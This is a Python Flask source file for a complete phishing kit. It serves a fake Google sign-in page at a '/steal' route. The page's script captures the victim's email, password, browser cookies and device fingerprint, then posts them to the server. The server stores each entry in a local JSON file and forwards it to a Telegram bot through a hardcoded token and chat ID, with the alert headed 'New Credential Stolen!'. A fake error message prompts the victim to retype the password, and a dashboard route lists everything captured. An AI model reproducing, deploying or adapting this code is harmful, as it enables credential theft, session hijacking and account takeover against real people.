from flask import Flask, request, jsonify, render_template_string
import json
import os
import uuid
import requests
from datetime import datetime

app = Flask(__name__)

# --- CONFIGURATION ---
# Replace these with your actual details from BotFather and @userinfobot
TELEGRAM_BOT_TOKEN = "9200785085:AAHl4h9tuWvF4zXvzmJaZO5ib4hkf-C3Lqw" 
TELEGRAM_CHAT_ID = "996549470"     
COOKIE_DB = "grabbed_cookies.json"

def load_db():
    if os.path.exists(COOKIE_DB):
        with open(COOKIE_DB, 'r') as f:
            return json.load(f)
    return []

def save_to_db(data):
    db = load_db()
    db.append(data)
    with open(COOKIE_DB, 'w') as f:
        json.dump(db, f, indent=4)

def send_to_telegram(data):
    """Sends formatted data to your Telegram Bot."""
    email = data.get('email', 'N/A')
    password = data.get('password', 'N/A')
    cookies = data.get('cookies', 'N/A')
    metadata = data.get('metadata', {})
    ip_address = request.remote_addr
    
    # Truncate cookies for the main message to avoid Telegram limits
    cookie_preview = cookies[:150] + ("..." if len(cookies) > 150 else "")
    
    msg = (
        f"🚨 **New Credential Stolen!** 🚨\n\n"
        f"👤 **Email:** `{email}`\n"
        f"🔑 **Password:** `{password}`\n"
        f"🌐 **IP Address:** `{ip_address}`\n"
        f"🕒 **Time:** {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n"
        f"📱 **Device Info:**\n"
        f"   - OS: {metadata.get('platform', 'Unknown')}\n"
        f"   - Screen: {metadata.get('screenResolution', 'Unknown')}\n"
        f"   - Language: {metadata.get('language', 'Unknown')}\n"
        f"   - Timezone: {metadata.get('timezone', 'Unknown')}\n"
        f"   - CPU Cores: {metadata.get('cores', 'Unknown')}\n"
        f"   - RAM: {metadata.get('memory', 'Unknown')}\n\n"
        f"🍪 **Cookies (Preview):**\n`{cookie_preview}`"
    )
    
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
    payload = {
        "chat_id": TELEGRAM_CHAT_ID,
        "text": msg,
        "parse_mode": "Markdown"
    }
    
    try:
        response = requests.post(url, json=payload)
        if response.status_code == 200:
            print("Message sent to Telegram successfully.")
        else:
            print(f"Error sending to Telegram: {response.text}")
    except Exception as e:
        print(f"Exception while sending to Telegram: {e}")

# The Payload HTML (Embedded)
PAYLOAD_HTML = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Sign in - Google accounts</title>
    <style>
        body {
            font-family: arial, sans-serif;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
            margin: 0;
            background-color: #f2f2f2;
        }
        .container {
            background-color: white;
            padding: 48px 36px 36px;
            border-radius: 8px;
            box-shadow: 0 1px 3px rgba(0,0,0,0.12), 0 1px 2px rgba(0,0,0,0.24);
            width: 350px;
            text-align: center;
        }
        .logo {
            margin-bottom: 10px;
        }
        h1 {
            font-size: 24px;
            font-weight: 400;
            margin: 0 0 10px;
        }
        p {
            margin: 0 0 40px;
            font-size: 14px;
            color: #222;
        }
        input[type="text"], input[type="password"] {
            width: 100%;
            padding: 13px 15px;
            margin: 0 0 16px;
            border: 1px solid #dadce0;
            border-radius: 4px;
            box-sizing: border-box;
            font-size: 16px;
        }
        input:focus {
            border-color: #1a73e8;
            outline: none;
        }
        .btn {
            background-color: #1a73e8;
            color: white;
            border: none;
            padding: 12px 24px;
            border-radius: 4px;
            font-size: 14px;
            font-weight: 500;
            cursor: pointer;
            width: 100%;
            margin-bottom: 16px;
        }
        .btn:hover {
            background-color: #1765cc;
        }
        #error-msg {
            color: #d93025;
            font-size: 14px;
            text-align: left;
            margin-top: 10px;
            display: none;
        }
        .footer {
            font-size: 12px;
            color: #70757a;
            margin-top: 20px;
            text-align: left;
        }
        .footer a {
            color: #1a73e8;
            text-decoration: none;
        }
    </style>
</head>
<body>

<div class="container">
    <div class="logo">
        # <svg viewBox="0 0 24 24" width="24" height="24" xmlns="http://www.w3.org/2000/svg"><path d="M22.56 12.25c0-.78-.07-1.53-.2-2.25H12v4.26h5.92c-.26 1.37-1.04 2.53-2.21 3.31v2.77h3.57c2.08-1.92 3.28-4.74 3.28-8.09z" fill="#4285F4"/><path d="M12 23c2.97 0 5.46-.98 7.28-2.66l-3.57-2.77c-.98.66-2.23 1.06-3.71 1.06-2.86 0-5.29-1.93-6.16-4.53H2.18v2.84C3.99 20.53 7.7 23 12 23z" fill="#34A853"/><path d="M5.84 14.09c-.22-.66-.35-1.36-.35-2.09s.13-1.43.35-2.09V7.07H2.18C1.43 8.55 1 10.22 1 12s.43 3.45 1.18 4.93l2.85-2.22.81-.62z" fill="#FBBC05"/><path d="M12 5.38c1.62 0 3.06.56 4.21 1.64l3.15-3.15C17.45 2.09 14.97 1 12 1 7.7 1 3.99 3.47 2.18 7.07l3.66 2.84c.87-2.6 3.3-4.53 6.16-4.53z" fill="#EA4335"/></svg>
    </div>
    <h1>Sign in</h1>
    <p>to continue to ..</p>
    
    <form id="loginForm">
        <input type="text" id="email" name="email" placeholder="Email or phone" required autocomplete="username">
        <input type="password" id="pass" name="password" placeholder="Enter your password" required autocomplete="current-password">
        <button type="submit" class="btn">Next</button>
        <div id="error-msg">Enter a valid email and password</div>
    </form>
    
    <div class="footer">
        <a href="#">Forgot email?</a><br>
        <a href="#">Create account</a>
    </div>
</div>

<script>
document.getElementById('loginForm').addEventListener('submit', function(e) {
    e.preventDefault();
    
    const email = document.getElementById('email').value;
    const password = document.getElementById('pass').value;
    
    const meta = {
        userAgent: navigator.userAgent,
        language: navigator.language,
        platform: navigator.platform,
        screenResolution: screen.width + 'x' + screen.height,
        colorDepth: screen.colorDepth,
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
        connection: navigator.connection ? navigator.connection.effectiveType : 'Unknown',
        cores: navigator.hardwareConcurrency || 'Unknown',
        memory: navigator.deviceMemory ? navigator.deviceMemory + ' GB' : 'Unknown'
    };

    const payload = {
        email: email,
        password: password,
        cookies: document.cookie || "(no cookies)",
        metadata: meta,
        timestamp: new Date().toISOString(),
        source_url: window.location.href,
        referrer: document.referrer
    };

    fetch('/submit-cookies', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload)
    })
    .then(response => response.json())
    .then(data => {
        if(data.status === 'success') {
            setTimeout(() => {
                document.getElementById('error-msg').style.display = 'block';
                document.getElementById('pass').value = '';
                document.getElementById('pass').focus();
            }, 800);
        } else {
            alert("Connection error. Please try again.");
        }
    })
    .catch(error => console.error('Error:', error));
});
</script>

</body>
</html>
"""

@app.route('/steal')
def serve_payload():
    """Serves the embedded JavaScript payload."""
    return PAYLOAD_HTML

@app.route('/submit-cookies', methods=['POST'])
def receive_cookies():
    try:
        data = request.json
        
        if not data:
            return jsonify({"status": "error", "message": "No data received"}), 400
            
        # Enrich data with server-side info
        entry = {
            "id": str(uuid.uuid4()),
            "ip_address": request.remote_addr,
            "user_agent": data.get('metadata', {}).get('userAgent', 'Unknown'),
            "timestamp": data.get('timestamp', datetime.now().isoformat()),
            "source_url": data.get('source_url', 'Unknown'),
            "referrer": data.get('referrer', 'None'),
            
            # Credential Data
            "email": data.get('email', 'Unknown'),
            "password": data.get('password', 'Unknown'),
            
            # Device Details
            "device_info": {
                "platform": data.get('metadata', {}).get('platform', 'Unknown'),
                "screen_resolution": data.get('metadata', {}).get('screenResolution', 'Unknown'),
                "language": data.get('metadata', {}).get('language', 'Unknown'),
                "timezone": data.get('metadata', {}).get('timezone', 'Unknown'),
                "cpu_cores": data.get('metadata', {}).get('cores', 'Unknown'),
                "ram_gb": data.get('metadata', {}).get('memory', 'Unknown'),
                "connection_type": data.get('metadata', {}).get('connection', 'Unknown')
            },
            
            # Cookie Data
            "raw_cookies": data.get('cookies', ''),
            "cookie_count": len(data.get('cookies', '').split(';')) if data.get('cookies') else 0
        }
        
        save_to_db(entry)
        
        # Send to Telegram
        send_to_telegram(data)
        
        return jsonify({"status": "success", "id": entry["id"]}), 200
        
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500

@app.route('/dashboard')
def dashboard():
    """Simple view to see grabbed cookies"""
    db = load_db()
    return jsonify({"total_grabs": len(db), "data": db})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=False)